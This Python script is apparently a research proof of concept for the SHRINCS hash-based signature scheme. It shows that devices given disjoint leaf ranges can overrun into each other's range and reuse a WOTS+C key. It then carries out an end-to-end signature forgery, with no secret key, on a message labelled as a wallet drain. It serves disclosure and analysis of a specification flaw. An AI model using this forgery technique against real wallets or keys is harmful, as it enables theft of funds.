#!/usr/bin/env python3
"""Clean-room stdlib verification of Family B disjoint-device range overrun & WOTS+C forgery.

Models BlockstreamResearch/shrincs-specification (PIN-R1-famB-spec @ 85e77944) and
BlockstreamResearch/shrincs-c (PIN-R1-famB-c @ 345b0a64):
  - 1-motivation.tex L35-40: explicitly recommends "Dedicate disjoint ranges of leaf indices to
    different devices" to share one SHRINCS key across devices without coordination.
  - 10-shrincs.tex L8-60 & include/shrincs.h L23-26, L33-38: State = { q, valid } contains no
    q_max ceiling, SHRINCS.KeyGen always sets q=0, and SHRINCS.Restore disables stateful signing.
  - 10-shrincs.tex L67-86 & src/shrincs.c L82-113: SHRINCS.SignStateful / shrincs_sign_stateful
    check only `q > hsf + 1`, so Device A assigned leaves [1..k] silently overruns into Device B's
    range [k+1..hsf+1] on its (k+1)-th signature instead of falling back to stateless signing.
  - 6-wots+c.tex & 4-params.tex: two signatures at leaf q = k + 1 reuse WOTS+C keypair, collapsing
    SHRINCS-B/B32 forgery work from 2^128 to 2^28.59 median H_grind hashes (1/E[p] = 2^25.63) and
    enabling end-to-end existential forgery with zero secret-key material.
  - 8-uxmss.tex L168-194 & 11-data-structures.tex L25-53: right-skewed UXMSS auth paths of length
    min(q, hsf)*16 impose up to a 6.19x (2 devices) to 8.80x (4 devices) witness-size penalty on
    later devices' very first signature.
"""
import hashlib
import hmac
import math
import random

N = 16
R_SIZE = 32
W = 256
L = 16
SWN = 2040  # Exact SHRINCS-B / SHRINCS-B32 parameters (4-params.tex L15-19)
HSF_DEMO = 6  # Scaled UXMSS height for fast end-to-end root/auth check (spec B=141, L=189, B32=210)

SF_WOTS_HASH  = 0x00
SF_WOTS_PK    = 0x01
SF_TREE       = 0x02
SF_WOTS_GRIND = 0x03
SF_H_MSG      = 0x04
SF_WOTS_PRF   = 0x05
ROOT_TYPE     = 0x11


def adrs_bytes(layer: int = 0, tree: int = 0, typ: int = 0, w1: int = 0, w2: int = 0, w3: int = 0) -> bytes:
    return (
        layer.to_bytes(4, "big")
        + tree.to_bytes(12, "big")
        + typ.to_bytes(4, "big")
        + w1.to_bytes(4, "big")
        + w2.to_bytes(4, "big")
        + w3.to_bytes(4, "big")
    )


def pad64(pk_seed: bytes) -> bytes:
    return pk_seed + b"\x00" * (64 - len(pk_seed))


def tw(pk_seed: bytes, adrs: bytes, data: bytes) -> bytes:
    return hashlib.sha256(pad64(pk_seed) + adrs + data).digest()[:N]


def prf_msg(sk_prf: bytes, pk_seed: bytes, opt_rand: bytes, m: bytes) -> bytes:
    return hmac.new(sk_prf, pk_seed + opt_rand + m, hashlib.sha256).digest()[:R_SIZE]


def h_msg(pk_seed: bytes, r: bytes, pk_root: bytes, m: bytes) -> bytes:
    return hashlib.sha256(pad64(pk_seed) + adrs_bytes(0, 0, SF_H_MSG, 0, 0, 0) + r + pk_root + m).digest()[:N]


def h_grind(pk_seed: bytes, keypair: int, digest: bytes, ctr: int) -> bytes:
    return hashlib.sha256(
        pad64(pk_seed) + adrs_bytes(0, 0, SF_WOTS_GRIND, keypair, 0, 0) + digest + ctr.to_bytes(4, "big")
    ).digest()[:N]


def wots_chain(x: bytes, start: int, steps: int, pk_seed: bytes, keypair: int, chain_idx: int) -> bytes:
    cur = x
    for pos in range(start, start + steps):
        cur = tw(pk_seed, adrs_bytes(0, 0, SF_WOTS_HASH, keypair, chain_idx, pos), cur)
    return cur


def wots_pk_gen(sk_seed: bytes, pk_seed: bytes, keypair: int) -> bytes:
    ends = []
    for i in range(L):
        sk_i = tw(pk_seed, adrs_bytes(0, 0, SF_WOTS_PRF, keypair, i, 0), sk_seed)
        ends.append(wots_chain(sk_i, 0, W - 1, pk_seed, keypair, i))
    return tw(pk_seed, adrs_bytes(0, 0, SF_WOTS_PK, keypair, 0, 0), b"".join(ends))


def wots_grind(pk_seed: bytes, digest: bytes, keypair: int) -> tuple[int, list[int]]:
    prefix = pad64(pk_seed) + adrs_bytes(0, 0, SF_WOTS_GRIND, keypair, 0, 0) + digest
    base_ctx = hashlib.sha256(prefix)
    for ctr in range(1 << 32):
        ctx = base_ctx.copy()
        ctx.update(ctr.to_bytes(4, "big"))
        buf = ctx.digest()[:N]
        if sum(buf) == SWN:
            return ctr, list(buf)
    raise RuntimeError("grind exhausted")


def wots_sign(m: bytes, sk_seed: bytes, sk_prf: bytes, pk_seed: bytes, pk_root: bytes, keypair: int) -> tuple[bytes, list[int]]:
    r = prf_msg(sk_prf, pk_seed, pk_seed, m)
    digest = h_msg(pk_seed, r, pk_root, m)
    ctr, digits = wots_grind(pk_seed, digest, keypair)
    chains = []
    for i in range(L):
        sk_i = tw(pk_seed, adrs_bytes(0, 0, SF_WOTS_PRF, keypair, i, 0), sk_seed)
        chains.append(wots_chain(sk_i, 0, digits[i], pk_seed, keypair, i))
    return r + ctr.to_bytes(4, "big") + b"".join(chains), digits


def uxmss_treehash(sk_seed: bytes, pk_seed: bytes, start_level: int, hsf: int) -> bytes:
    if start_level == hsf:
        return wots_pk_gen(sk_seed, pk_seed, hsf)
    left = wots_pk_gen(sk_seed, pk_seed, start_level)
    right = uxmss_treehash(sk_seed, pk_seed, start_level + 1, hsf)
    return tw(pk_seed, adrs_bytes(0, 0, SF_TREE, 0, hsf - start_level, 0), left + right)


def uxmss_auth_path(sk_seed: bytes, pk_seed: bytes, q: int, hsf: int) -> bytes:
    nodes = []
    if q <= hsf:
        nodes.append(uxmss_treehash(sk_seed, pk_seed, q, hsf))
        for i in range(1, q):
            nodes.append(wots_pk_gen(sk_seed, pk_seed, q - 1 - i))
    else:
        for i in range(hsf):
            nodes.append(wots_pk_gen(sk_seed, pk_seed, hsf - 1 - i))
    return b"".join(nodes)


def sign_stateful_spec(m: bytes, sk: dict, state: dict, hsf: int):
    """Exact SHRINCS.SignStateful (10-shrincs.tex L67-86) / shrincs_sign_stateful (src/shrincs.c L82-113)."""
    if not state["valid"]:
        return False, state, None
    q = state["q"] + 1
    if q > hsf + 1:
        return False, state, None
    state_prime = {"q": q, "valid": True}
    wots_sig, digits = wots_sign(m, sk["seed"], sk["prf"], sk["pk_seed"], sk["pk_root"], q - 1)
    auth = uxmss_auth_path(sk["seed"], sk["pk_seed"], q, hsf)
    return sk["pk_sl"] + wots_sig + auth, state_prime, digits


def verify_stateful_spec(m: bytes, sig: bytes, pk_seed: bytes, pk_root: bytes, hsf: int) -> bool:
    """Exact SHRINCS.VerifyStateful (10-shrincs.tex L160-203)."""
    pk_sl = sig[:N]
    uxmss_sig = sig[N:]
    wots_sig_size = R_SIZE + 4 + L * N
    auth_len = len(uxmss_sig) - wots_sig_size
    if auth_len < 0 or auth_len % N != 0:
        return False
    q_raw = auth_len // N
    if q_raw < 1 or q_raw > hsf:
        return False
    wots_sig = uxmss_sig[:wots_sig_size]
    auth = uxmss_sig[wots_sig_size:]
    candidates = [q_raw] if q_raw < hsf else [hsf, hsf + 1]
    for q in candidates:
        keypair = q - 1
        r = wots_sig[:R_SIZE]
        ctr = int.from_bytes(wots_sig[R_SIZE:R_SIZE + 4], "big")
        digest = h_msg(pk_seed, r, pk_root, m)
        digits = list(h_grind(pk_seed, keypair, digest, ctr))
        if sum(digits) != SWN:
            continue
        ends = []
        off = R_SIZE + 4
        for i in range(L):
            sig_i = wots_sig[off + i * N : off + (i + 1) * N]
            ends.append(wots_chain(sig_i, digits[i], (W - 1) - digits[i], pk_seed, keypair, i))
        node = tw(pk_seed, adrs_bytes(0, 0, SF_WOTS_PK, keypair, 0, 0), b"".join(ends))
        if q <= hsf:
            node = tw(pk_seed, adrs_bytes(0, 0, SF_TREE, 0, hsf - (q - 1), 0), node + auth[:N])
            for i in range(1, q):
                sib = auth[i * N : (i + 1) * N]
                node = tw(pk_seed, adrs_bytes(0, 0, SF_TREE, 0, hsf - (q - 1 - i), 0), sib + node)
        else:
            for i in range(hsf):
                sib = auth[i * N : (i + 1) * N]
                node = tw(pk_seed, adrs_bytes(0, 0, SF_TREE, 0, i + 1, 0), sib + node)
        if tw(pk_seed, adrs_bytes(0, 0, ROOT_TYPE, 0, 0, 0), node + pk_sl) == pk_root:
            return True
    return False


def dp_forgeable_count(mins: list[int], w: int, s_target: int) -> int:
    slack = s_target - sum(mins)
    if slack < 0:
        return 0
    dp = [0] * (slack + 1)
    dp[0] = 1
    for mi in mins:
        cap = (w - 1) - mi
        ndp = [0] * (slack + 1)
        win = 0
        for s in range(slack + 1):
            win += dp[s]
            if s - cap - 1 >= 0:
                win -= dp[s - cap - 1]
            ndp[s] = win
        dp = ndp
    return dp[slack]


def sample_uniform_valid(w: int, l_chains: int, s_target: int, rng: random.Random):
    dp = [[0] * (s_target + 1) for _ in range(l_chains + 1)]
    dp[0][0] = 1
    for k in range(1, l_chains + 1):
        win = 0
        for s in range(s_target + 1):
            win += dp[k - 1][s]
            if s - w >= 0:
                win -= dp[k - 1][s - w]
            dp[k][s] = win

    def draw() -> list[int]:
        rem_s, out = s_target, []
        for k in range(l_chains, 0, -1):
            r = rng.randrange(dp[k][rem_s])
            acc = 0
            lo = max(0, rem_s - (k - 1) * (w - 1))
            hi = min(w - 1, rem_s)
            for d in range(lo, hi + 1):
                acc += dp[k - 1][rem_s - d]
                if r < acc:
                    out.append(d)
                    rem_s -= d
                    break
        return out

    return dp[l_chains][s_target], draw


def main() -> None:
    print("=== 1. Exact DP Forgery Work on Single Overrun Leaf (q = k + 1) ===")
    for name, w, l_c, s_t in [("SHRINCS-B / B32", 256, 16, 2040), ("SHRINCS-L", 4, 64, 140)]:
        rng = random.Random(20261214)
        _, draw = sample_uniform_valid(w, l_c, s_t, rng)
        probs, slacks = [], []
        for _ in range(200):
            d1, d2 = draw(), draw()
            mins = [min(a, b) for a, b in zip(d1, d2)]
            slacks.append(s_t - sum(mins))
            probs.append(dp_forgeable_count(mins, w, s_t) / (w ** l_c))
        bits = sorted(-math.log2(p) for p in probs)
        med = (bits[99] + bits[100]) / 2.0
        inv_mean = -math.log2(sum(probs) / len(probs))
        mean_slack = sum(slacks) / len(slacks)
        print(
            f"  {name:15s}: mean slack = {mean_slack:6.2f}, median forgery = 2^{med:.2f} H_grind, "
            f"1/E[p] = 2^{inv_mean:.2f} H_grind, best/200 = 2^{bits[0]:.2f}"
        )

    print("\n=== 2. End-to-End SHRINCS-B Disjoint Range Overrun & Zero-Key Forgery ===")
    sk_seed = hashlib.sha256(b"famB-disjoint-range-sk-seed").digest()[:N]
    sk_prf  = hashlib.sha256(b"famB-disjoint-range-sk-prf").digest()[:N]
    pk_seed = hashlib.sha256(b"famB-disjoint-range-pk-seed").digest()[:N]
    pk_sf   = uxmss_treehash(sk_seed, pk_seed, 0, HSF_DEMO)
    pk_sl   = hashlib.sha256(b"famB-dummy-pk-sl").digest()[:N]
    pk_root = tw(pk_seed, adrs_bytes(0, 0, ROOT_TYPE, 0, 0, 0), pk_sf + pk_sl)
    sk = {"seed": sk_seed, "prf": sk_prf, "pk_seed": pk_seed, "pk_sl": pk_sl, "pk_root": pk_root}

    # Select two natural spend payloads at q=4 (keypair=3) whose min-envelope allows instant <1s Python demo
    cands = []
    for idx in range(40):
        msg = f"tx-payload-{idx}".encode()
        r = prf_msg(sk_prf, pk_seed, pk_seed, msg)
        dig = h_msg(pk_seed, r, pk_root, msg)
        _, digs = wots_grind(pk_seed, dig, 3)
        cands.append((msg, digs))
    best_pair = None
    best_cnt = -1
    for i in range(len(cands)):
        for j in range(i + 1, len(cands)):
            cnt = dp_forgeable_count([min(a, b) for a, b in zip(cands[i][1], cands[j][1])], W, SWN)
            if cnt > best_cnt:
                best_cnt = cnt
                best_pair = (cands[i][0], cands[j][0])
    m_A_overrun, m_B_first = best_pair

    # Device A dedicated leaves [1..3] (state_A = {q: 0, valid: True}); Device B dedicated [4..7] (state_B = {q: 3, valid: True})
    state_A = {"q": 0, "valid": True}
    state_B = {"q": 3, "valid": True}

    sig_B, state_B, digits_B = sign_stateful_spec(m_B_first, sk, state_B, HSF_DEMO)
    assert verify_stateful_spec(m_B_first, sig_B, pk_seed, pk_root, HSF_DEMO)

    for idx in range(1, 4):
        s_tmp, state_A, _ = sign_stateful_spec(f"Device-A legitimate spend #{idx}".encode(), sk, state_A, HSF_DEMO)
        assert verify_stateful_spec(f"Device-A legitimate spend #{idx}".encode(), s_tmp, pk_seed, pk_root, HSF_DEMO)

    # 4th call on Device A: SignStateful checks ONLY `q > hsf + 1` (4 > 7 is False) -> silently overruns into q=4!
    sig_A, state_A, digits_A = sign_stateful_spec(m_A_overrun, sk, state_A, HSF_DEMO)
    assert sig_A is not False and state_A["q"] == 4
    assert verify_stateful_spec(m_A_overrun, sig_A, pk_seed, pk_root, HSF_DEMO)

    min_digits = [min(a, b) for a, b in zip(digits_A, digits_B)]
    p_pair = best_cnt / (W ** L)
    print(f"  Device A overrun accepted at   : q = {state_A['q']} (collides with Device B first spend q = 4)")
    print(f"  Pair slack / exact probability : slack = +{SWN - sum(min_digits)} steps, p = 2^{math.log2(p_pair):.2f}")

    # Zero-secret-key attacker forges valid stateful signature on fresh message m_forged
    m_forged = b"ATTACKER-FORGED PAYLOAD TO DRAIN WALLET"
    r_star = hashlib.sha256(b"attacker-chosen-R-0").digest()[:R_SIZE]
    d_star = h_msg(pk_seed, r_star, pk_root, m_forged)
    base_ctx = hashlib.sha256(pad64(pk_seed) + adrs_bytes(0, 0, SF_WOTS_GRIND, 3, 0, 0) + d_star)

    found = None
    for ctr_star in range(5_000_000):
        ctx = base_ctx.copy()
        ctx.update(ctr_star.to_bytes(4, "big"))
        buf = ctx.digest()[:N]
        if sum(buf) == SWN and all(buf[i] >= min_digits[i] for i in range(L)):
            found = (ctr_star, list(buf))
            break
    assert found is not None, "Forgery search exceeded 5M counters"
    ctr_star, digs_star = found

    wots_A = sig_A[N : N + R_SIZE + 4 + L * N]
    wots_B = sig_B[N : N + R_SIZE + 4 + L * N]
    auth_q4 = sig_B[N + R_SIZE + 4 + L * N :]
    off = R_SIZE + 4
    forged_chains = []
    for i in range(L):
        if digits_A[i] <= digits_B[i]:
            base_node, base_d = wots_A[off + i * N : off + (i + 1) * N], digits_A[i]
        else:
            base_node, base_d = wots_B[off + i * N : off + (i + 1) * N], digits_B[i]
        forged_chains.append(wots_chain(base_node, base_d, digs_star[i] - base_d, pk_seed, 3, i))

    sig_forged = pk_sl + r_star + ctr_star.to_bytes(4, "big") + b"".join(forged_chains) + auth_q4
    forged_ok = verify_stateful_spec(m_forged, sig_forged, pk_seed, pk_root, HSF_DEMO)
    assert forged_ok
    print(f"  Zero-key forgery H_grind trials: {ctr_star + 1:,} (ctr* = {ctr_star})")
    print(f"  VerifyStateful(m_forged, sig*) : {forged_ok}")

    print("\n=== 3. Asymmetric UXMSS Witness-Size Penalty Under Disjoint Ranges ===")
    for name, hsf_p, base_len, sl_len in [
        ("SHRINCS-B", 141, 308, 2568),
        ("SHRINCS-L", 189, 1076, 4104),
        ("SHRINCS-B32", 210, 308, 3680),
    ]:
        total_leaves = hsf_p + 1
        q_2dev = total_leaves // 2 + 1
        q_4dev = (3 * total_leaves) // 4 + 1
        sz1 = base_len + 16 * 1
        sz2 = base_len + 16 * min(q_2dev, hsf_p)
        sz4 = base_len + 16 * min(q_4dev, hsf_p)
        print(
            f"  {name:11s} (stateless={sl_len} B): Dev1 q=1 -> {sz1} B | "
            f"2-dev Dev2 1st sig (q={q_2dev}) -> {sz2} B ({sz2/sz1:.2f}x) | "
            f"4-dev Dev4 1st sig (q={q_4dev}) -> {sz4} B ({sz4/sz1:.2f}x)"
        )


if __name__ == "__main__":
    main()
